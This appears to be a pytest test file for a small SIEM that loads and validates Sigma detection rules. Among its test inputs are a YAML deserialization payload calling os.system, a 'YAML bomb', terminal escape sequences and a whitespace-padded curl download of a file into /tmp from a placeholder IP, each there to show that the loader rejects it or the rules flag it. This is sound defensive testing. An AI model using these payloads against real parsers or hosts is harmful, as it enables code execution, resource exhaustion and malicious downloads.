import json
import os
import re
from pathlib import Path

import pytest
from samples import NOON, demo, raw

from minisiem import correlation, rules
from minisiem.detection import MODIFIERS, RuleError
from minisiem.logsource import CATEGORIES, PRODUCTS, SERVICES
from minisiem.reader import parse_line
from minisiem.rules import LARGEST_FILE, RuleYaml, detect, load_rules, read_rule
from minisiem.schema import LONGEST_TEXT, parse_event

OUR_RULES = Path(__file__).parent.parent / "rules"

ID = "00000000-0000-4000-8000-000000000001"
OTHER_ID = "00000000-0000-4000-8000-000000000002"
SEARCH = {"process.name": "curl"}


def rule(**changes):
    """A rule as a file. JSON is also YAML. None removes a part."""
    parts = {
        "title": "A test",
        "id": ID,
        "level": "low",
        "logsource": {"product": "linux"},
        "detection": {"selection": SEARCH, "condition": "selection"},
    }
    parts.update(changes)
    return json.dumps({name: part for name, part in parts.items() if part is not None}).encode()


def lines(text, search='process.name: "curl"'):
    """A rule as a person writes it, with some more lines at the top."""
    return f"""{text}
title: A test
id: {ID}
level: low
logsource:
  product: linux
detection:
  selection:
    {search}
  condition: selection
""".encode()


def event(**fields):
    return parse_event(raw(**fields), NOON)


def refused(data):
    with pytest.raises(RuleError) as error:
        read_rule(data)
    message = str(error.value)
    assert message.isprintable() and message.isascii()
    return message


# --- a whole rule


def test_a_rule():
    tags = ["attack.credential-access", "attack.t1110", "attack.t1110.001", "cve.2026-1"]
    found = read_rule(rule(tags=tags, id=ID.upper(), level="critical"))
    assert (found.id, found.title, found.level) == (ID, "A test", "critical")
    assert found.techniques == ("T1110", "T1110.001")
    assert found.matches(event(process_name="curl"))
    assert not found.matches(event(process_name="wget"))


def test_the_logsource_is_a_part_of_the_test():
    found = read_rule(rule(logsource={"category": "process_creation"}))
    assert found.matches(event(process_name="curl", event_category="process", event_type="start"))
    assert not found.matches(event(process_name="curl", event_category="process"))


def test_the_names_of_sigma_belong_to_a_category():
    detection = {"selection": {"Image|endswith": "/curl"}, "condition": "selection"}
    found = read_rule(rule(logsource={"category": "process_creation"}, detection=detection))
    fields = {"event_category": "process", "event_type": "start"}
    assert found.matches(event(process_executable="/bin/curl", **fields))
    assert "unknown field 'Image'" in refused(rule(detection=detection))


def test_the_parts_for_people():
    everything = {name: "a text" for name in rules.FOR_PEOPLE}
    for status in ("stable", "test", "experimental", "deprecated", "unsupported"):
        assert read_rule(rule(**everything, status=status, taxonomy="sigma", tags=[])).id == ID


@pytest.mark.parametrize("name", [*rules.NEEDED, *rules.FOR_EVENTS])
def test_something_is_missing(name):
    assert refused(rule(**{name: None})) == f"{name} is missing"


@pytest.mark.parametrize("name", ["filter", "action", "detecton", "scope", "\x1b"])
def test_a_part_that_is_not_supported(name):
    assert refused(rule(**{name: "x"})).startswith(f"{name!a} is not supported. Supported: title, ")


@pytest.mark.parametrize(
    ("changes", "reason"),
    [
        ({"title": "a\x1b[2J"}, "title: must be one line of text"),
        ({"title": "a\nb"}, "title: must be one line of text"),
        ({"title": ["a"]}, "title: must be one line of text"),
        ({"name": "a\x1b[2J"}, "name: must be one line of text"),
        ({"name": ["a"]}, "name: must be one line of text"),
        ({"id": "1"}, "id: must be a UUID"),
        ({"id": ID + "\n"}, "id: must be a UUID"),
        ({"id": [ID]}, "id: must be a UUID"),
        ({"level": "hihg"}, "level: not one of: informational, low, medium, high, critical"),
        ({"level": ["high"]}, "level: not one of"),
        ({"status": "new"}, "status: not one of: stable, test"),
        ({"taxonomy": "splunk"}, "taxonomy: not one of: sigma"),
        ({"tags": ["attack.t111"]}, "tags: 'attack.t111' is no technique"),
        ({"tags": ["attack.t1110.1"]}, "tags: 'attack.t1110.1' is no technique"),
        ({"tags": "attack.t11100"}, "tags: 'attack.t11100' is no technique"),
        ({"logsource": {"product": "vms"}}, "logsource: 'vms' is not supported"),
        ({"detection": "x"}, "detection: needs searches and one condition"),
        ({"detection": {"a": SEARCH}}, "detection: needs searches and one condition"),
        ({"detection": {"a": SEARCH, "condition": ["a"]}}, "needs searches and one condition"),
        ({"detection": {"condition": "a"}}, "detection: condition: there is no search 'a'"),
        ({"detection": {"a": SEARCH, "condition": "b"}}, "condition: there is no search 'b'"),
        ({"detection": {"a": {"b": "c"}, "condition": "a"}}, "detection: a: 'b': unknown field"),
        (
            {"detection": {"a": SEARCH, "timeframe": "5m", "condition": "a"}},
            "detection: timeframe is not supported",
        ),
        ({"detection": {"all": SEARCH, "condition": "all"}}, "'all' is not possible as a name"),
        ({"detection": {"a b": SEARCH, "condition": "a b"}}, "'a b' is not possible as a name"),
    ],
)
def test_rules_with_a_mistake(changes, reason):
    assert reason in refused(rule(**changes))


@pytest.mark.parametrize("name", ["and", "or", "not", "of", "them", "1", "any", "all"])
def test_names_with_a_meaning_in_a_condition(name):
    detection = {name: SEARCH, "condition": "1 of *"}
    assert f"{name!r} is not possible as a name" in refused(rule(detection=detection))


# --- YAML


@pytest.mark.parametrize(
    "value",
    # Normally: False, True, 8, 1342, a date, 1000, infinity, 16, a merge, a number
    ["no", "On", "010", "22:22", "2026-12-31", "1_000", ".inf", "0x10", "<<", "="],
)
def test_a_text_stays_a_text(value):
    found = read_rule(lines("", f"process.name: {value}"))
    assert found.matches(event(process_name=value))


def test_numbers_are_numbers_in_the_schema():
    found = read_rule(lines("", "process.pid|gte: 4120"))
    assert found.matches(event(process_pid=30000))
    assert "whole number" in refused(lines("", "process.pid: 010x"))


def test_the_normal_rules_for_yaml_did_not_change():
    import yaml

    assert yaml.safe_load("[no, 010, 22:22, ~]") == [False, 8, 1342, None]
    assert yaml.load("[no, 010, 22:22, ~]", RuleYaml) == [  # noqa: S506
        "no",
        "010",
        "22:22",
        None,
    ]


@pytest.mark.parametrize("value", ["", "~", "null", "NULL"])
def test_null_in_yaml(value):
    found = read_rule(lines("", f"process.name: {value}"))
    assert found.matches(event())
    assert not found.matches(event(process_name="null"))


@pytest.mark.parametrize("value", ["'null'", '"~"', "nullx", "nul"])
def test_a_text_that_looks_like_null(value):
    found = read_rule(lines("", f"process.name: {value}"))
    assert not found.matches(event())
    assert found.matches(event(process_name=value.strip("'\"")))


def test_the_same_name_twice():
    # The library would forget the first line, and the rule would only look for wget.
    twice = lines("", 'process.name: "curl"\n    process.name: "wget"')
    assert refused(twice) == "line 10: 'process.name' is there twice"
    assert refused(lines("level: high")) == "line 4: 'level' is there twice"


def test_a_yaml_bomb():
    # Ten lines like this are ten gigabytes.
    bomb = "references:\n  - &a [x, x, x, x, x, x, x, x, x, x]\n  - &b [*a, *a, *a, *a, *a]"
    assert refused(lines(bomb)) == "line 3: aliases are not supported"


@pytest.mark.parametrize(
    ("data", "reason"),
    [
        (b"", "not a Sigma rule"),
        (b"- a\n- b", "not a Sigma rule"),
        (b"just a text", "not a Sigma rule"),
        (b"a: [1, 2", "line 1: expected ',' or ']'"),
        (b"a: b\n\tc: d", "line 2: found character '\\\\t'"),
        (b"\xff\xfe\xff", "not valid YAML"),
        (b"title: \x00", "not valid YAML"),
        (b"title: \xc3(", "not valid YAML"),
        (b"[" * 100_000, "not valid YAML"),
        (b"a: " + b"{a: " * 5_000, "not valid YAML"),
        (b"~: a", "line 1: a name must be a text"),
        (b"[a, b]: c", "line 1: a name must be a text"),
        (b"!!int 5: c", "line 1: the type 'tag:yaml.org,2002:int' is not supported"),
        (lines("---") + b"---\n" + lines(""), "but found another document"),
        (lines("author: !!python/object/apply:os.system ['id']"), "line 1: the type 'tag:yaml"),
        (lines("author: !own x"), "line 1: the type '!own' is not supported"),
        # The library itself crashes with this one, and not with an error for YAML.
        (lines("date: !!timestamp x"), "line 1: the type 'tag:yaml.org,2002:timestamp'"),
        (lines("", "process.name: !!int 5"), "line 9: the type 'tag:yaml.org,2002:int'"),
        (lines("", "process.name: {a: b}"), "detection: selection: 'process.name': not a text"),
    ],
)
def test_files_that_are_no_rule(data, reason):
    assert reason in refused(data)


# --- files and folders


def test_a_folder(tmp_path):
    (tmp_path / "b").mkdir()
    (tmp_path / "b" / "one.yml").write_bytes(rule(title="One"))
    (tmp_path / "a.YAML").write_bytes(rule(title="Two", id=OTHER_ID))
    (tmp_path / "README.md").write_text("not a rule")
    loaded = load_rules([tmp_path])
    assert [each.title for each in loaded.rules] == ["Two", "One"]
    assert loaded.problems == []


def test_one_bad_rule_does_not_stop_the_others(tmp_path):
    (tmp_path / "bad.yml").write_bytes(rule(level="x"))
    (tmp_path / "good.yml").write_bytes(rule())
    loaded = load_rules([tmp_path])
    assert [each.id for each in loaded.rules] == [ID]
    [(path, reason)] = loaded.problems
    assert path == tmp_path / "bad.yml" and reason.startswith("level: not one of")


def test_the_same_id_twice(tmp_path):
    for name in ("a.yml", "b.yml"):
        (tmp_path / name).write_bytes(rule())
    loaded = load_rules([tmp_path])
    assert len(loaded.rules) == 1
    assert loaded.problems == [(tmp_path / "b.yml", f"the same id as {str(tmp_path / 'a.yml')!r}")]


def test_a_file_with_another_name(tmp_path):
    # Who names a file wants this file.
    path = tmp_path / "rule.txt"
    path.write_bytes(rule())
    assert len(load_rules([path]).rules) == 1


def problem(path):
    loaded = load_rules([path])
    assert loaded.rules == []
    [(where, reason)] = loaded.problems
    return where, reason


def test_no_file(tmp_path):
    missing = tmp_path / "missing.yml"
    assert problem(missing) == (missing, "cannot read it: No such file or directory")


def test_a_path_that_nobody_can_look_at():
    path = Path("x" * 5000)
    assert problem(path) == (path, "cannot read it: File name too long")


def test_folders_are_always_read_in_the_same_order(tmp_path):
    # Of two rules with the same id, the first one is used. This must not change from day to day.
    names = ("d", "b", "e", "a", "c")
    for name in names:
        (tmp_path / name).mkdir()
        (tmp_path / name / "x.yml").write_bytes(rule(title=name))
    loaded = load_rules([tmp_path])
    assert [each.title for each in loaded.rules] == ["a"]
    assert [path.parent.name for path, _ in loaded.problems] == ["b", "c", "d", "e"]


def test_a_folder_without_rules(tmp_path):
    # Maybe it is the wrong folder. "0 rules, 0 problems" would sound fine.
    assert problem(tmp_path) == (tmp_path, "no .yml file in this folder")


def test_a_link_to_a_folder(tmp_path):
    # Python does not follow it and says nothing, so the rules in it would be missing.
    rules_folder, other = tmp_path / "rules", tmp_path / "other"
    rules_folder.mkdir()
    other.mkdir()
    (rules_folder / "one.yml").write_bytes(rule())
    (other / "two.yml").write_bytes(rule(id=OTHER_ID))
    (rules_folder / "link").symlink_to(other)
    loaded = load_rules([rules_folder])
    assert len(loaded.rules) == 1
    assert loaded.problems == [(rules_folder / "link", "a link to a folder is not followed")]


def test_a_folder_that_we_may_not_read(tmp_path, monkeypatch):
    (tmp_path / "one.yml").write_bytes(rule())
    (tmp_path / "secret").mkdir()
    scandir = os.scandir

    def no_access(path):
        if str(path).endswith("secret"):
            raise PermissionError(13, "Permission denied", str(path))
        return scandir(path)

    monkeypatch.setattr(os, "scandir", no_access)
    loaded = load_rules([tmp_path])
    assert len(loaded.rules) == 1
    assert loaded.problems == [(tmp_path / "secret", "cannot read it: Permission denied")]


def test_a_pipe_with_the_name_of_a_rule(tmp_path):
    pipe = tmp_path / "pipe.yml"
    os.mkfifo(pipe)
    assert problem(tmp_path) == (pipe, "not a normal file")


def test_a_file_that_is_too_large(tmp_path):
    path = tmp_path / "large.yml"
    path.write_bytes(rule() + b" " * (LARGEST_FILE - len(rule())))
    assert len(load_rules([path]).rules) == 1
    path.write_bytes(rule() + b" " * (LARGEST_FILE + 1 - len(rule())))
    assert problem(path) == (path, "more than 1,000,000 bytes")


# --- correlations


def counting(number, *needed, name="", **parts):
    """A file with a correlation. Its id ends with this number."""
    kind = {"type": "temporal"} if len(needed) > 1 else {"type": "event_count"}
    if kind["type"] == "event_count":
        kind["condition"] = {"gte": "5"}
    raw = {"title": f"Number {number}", "id": f"{ID[:-1]}{number}", "level": "low"}
    raw["correlation"] = {**kind, "rules": list(needed), "timespan": "10m", **parts}
    return json.dumps({**raw, "name": name} if name else raw).encode()


@pytest.fixture
def folder(tmp_path):
    """A function that writes files into a folder and loads them."""

    def load(**files):
        for old in tmp_path.iterdir():
            old.unlink()
        for name, data in files.items():
            (tmp_path / f"{name}.yml").write_bytes(data)
        loaded = load_rules([tmp_path])
        return loaded, {path.stem: reason for path, reason in loaded.problems}

    return load


def test_a_correlation_finds_its_rule(folder):
    for needed in ("base", ID):
        loaded, problems = folder(a=counting(2, needed), b=rule(name="base"))
        assert problems == {}
        [found] = loaded.correlations
        assert (found.title, found.level, found.rules) == ("Number 2", "low", (ID,))
        assert loaded.files.keys() == {ID, OTHER_ID}


def test_the_order_of_correlations(folder):
    loaded, problems = folder(
        a=counting(4, "three", "base"),
        b=counting(3, "two", name="three"),
        c=counting(2, "base", name="two"),
        d=rule(name="base"),
    )
    assert problems == {}
    assert [each.title for each in loaded.correlations] == ["Number 2", "Number 3", "Number 4"]
    assert loaded.correlations[2].rules == (f"{ID[:-1]}3", ID)


def test_a_correlation_without_its_rule(folder):
    loaded, problems = folder(a=counting(2, "base", "other"), b=rule(name="base"))
    reason = "it is not here, it cannot be used, or it needs this correlation too"
    assert problems == {"a": f"correlation: rules: no 'other': {reason}"}
    assert (loaded.correlations, list(loaded.files)) == ([], [ID])
    # A rule with a mistake takes its correlations with it, and all of them say so.
    _, problems = folder(
        a=counting(2, "base", name="two"), b=counting(3, "two"), c=rule(name="base", level="x")
    )
    assert problems.keys() == {"a", "b", "c"}
    assert "no 'base'" in problems["a"] and "no 'two'" in problems["b"]


def test_correlations_that_need_each_other(folder):
    loaded, problems = folder(
        a=counting(2, "three", name="two"),
        b=counting(3, "two", name="three"),
        c=counting(4, "four", name="four"),
        d=rule(name="base"),
        e=counting(5, "base"),
    )
    assert problems.keys() == {"a", "b", "c"}
    # The others still work.
    assert [each.title for each in loaded.correlations] == ["Number 5"]


def test_the_same_rule_with_its_name_and_its_id(folder):
    loaded, problems = folder(a=counting(2, "base", ID), b=rule(name="base"))
    assert problems == {
        "a": "correlation: rules: a rule is there twice, with its name and with its id"
    }
    assert loaded.correlations == []


def test_two_rules_with_one_name(folder, tmp_path):
    # A correlation could take the wrong one.
    _, problems = folder(a=rule(name="base"), b=rule(id=OTHER_ID, name="base"))
    assert problems == {"b": f"the same name as {str(tmp_path / 'a.yml')!r}"}
    _, problems = folder(a=rule(), b=rule(id=OTHER_ID, name=ID))
    assert problems == {"b": f"the same name as {str(tmp_path / 'a.yml')!r}"}
    _, problems = folder(a=rule(), b=rule(id=OTHER_ID))
    assert problems == {}


def test_a_correlation_with_a_mistake():
    message = refused(counting(2, "base", timespan="10"))
    assert message.startswith("correlation: timespan: '10' is not possible")
    both = json.loads(counting(2, "base")) | {"detection": {}}
    assert refused(json.dumps(both).encode()).startswith("'detection' is not supported")
    assert refused(rule(correlation="x")).startswith("'logsource' is not supported")
    alone = {"title": "A test", "id": ID, "level": "low", "correlation": None}
    assert refused(json.dumps(alone).encode()) == "correlation is missing"


# --- the rules of this project. Their own test events are in rules/*.tests.jsonl


@pytest.fixture(scope="module")
def ours():
    loaded = load_rules([OUR_RULES])
    assert loaded.problems == []
    return loaded.rules


def titles(ours, one_event):
    return [each.title for each in detect(ours, one_event)]


def test_our_rules_and_the_demo(ours):
    events = [parse_line(line.encode(), NOON) for line in demo()[:8]]
    failed, worked = "Failed SSH login", "SSH login"
    download = "Download to a folder for temporary files"
    found = [titles(ours, each) for each in events]
    assert found == [[failed]] * 4 + [[worked], [download], [], []]


def test_an_attacker_who_hides_behind_spaces(ours):
    command = " " * LONGEST_TEXT + "curl -o /tmp/x http://192.0.2.1/x"
    start = {"event_category": "process", "event_type": "start"}
    assert titles(ours, event(process_command_line=command, **start)) == [
        "Command line that is too long for minisiem"
    ]


def test_every_name_in_the_readme():
    # The README promises which part of Sigma works.
    readme = (OUR_RULES.parent / "README.md").read_text()
    section = readme.partition("## Rules")[2].partition("\n## ")[0]
    words = set(re.findall(r"`([^`\s]+)`", section))
    names = {name for each in CATEGORIES.values() for name in each.names}
    assert {*rules.NEEDED, *rules.FOR_EVENTS, *rules.KNOWN} <= words
    assert {*MODIFIERS, *CATEGORIES, *PRODUCTS, *SERVICES, *names} <= words
    assert {*correlation.KNOWN, *correlation.KINDS} <= words
